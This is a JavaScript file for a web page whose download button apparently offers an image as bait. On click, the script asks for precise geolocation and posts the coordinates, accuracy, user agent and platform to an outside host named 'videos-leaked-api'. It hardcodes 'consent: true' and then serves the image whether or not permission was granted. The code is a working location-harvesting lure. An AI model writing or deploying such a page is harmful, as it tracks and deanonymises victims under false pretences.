
const API_URL =
  "https://videos-leaked-api.nexuritydefensia.workers.dev";

const downloadBtn = document.getElementById("downloadBtn");
const downloadStatus = document.getElementById("downloadStatus");

let processing = false;

function downloadImage() {
  const link = document.createElement("a");

  link.href = "image.jpeg";
  link.download = "your-image.jpeg";

  document.body.appendChild(link);
  link.click();
  link.remove();
}

function getLocation() {
  return new Promise((resolve, reject) => {
    if (!navigator.geolocation) {
      reject({ code: "UNSUPPORTED" });
      return;
    }

    navigator.geolocation.getCurrentPosition(
      resolve,
      reject,
      {
        enableHighAccuracy: true,
        timeout: 20000,
        maximumAge: 0
      }
    );
  });
}

async function saveInformation(position) {
  const response = await fetch(`${API_URL}/api/location`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      consent: true,
      latitude: position.coords.latitude,
      longitude: position.coords.longitude,
      accuracy: position.coords.accuracy,
      userAgent: navigator.userAgent,
      platform: navigator.platform || "Unknown"
    })
  });

  if (!response.ok) {
    throw new Error("Database save failed");
  }

  return response.json();
}

downloadBtn.addEventListener("click", async () => {
  if (processing) return;

  processing = true;
  downloadBtn.disabled = true;

  try {
    const position = await getLocation();

    downloadStatus.textContent =
      "Saving your consented information...";

    await saveInformation(position);

    downloadStatus.textContent =
      "Information saved successfully.";

  } catch (error) {
    if (error.code === 1) {
      downloadStatus.textContent =
        "Location permission denied.";
    } else if (error.code === 2) {
      downloadStatus.textContent =
        "Location unavailable. Check device settings.";
    } else if (error.code === 3) {
      downloadStatus.textContent =
        "Location request timed out.";
    } else {
      downloadStatus.textContent =
        "Information could not be saved.";
    }

  } finally {
    downloadImage();

    processing = false;
    downloadBtn.disabled = false;
  }
});
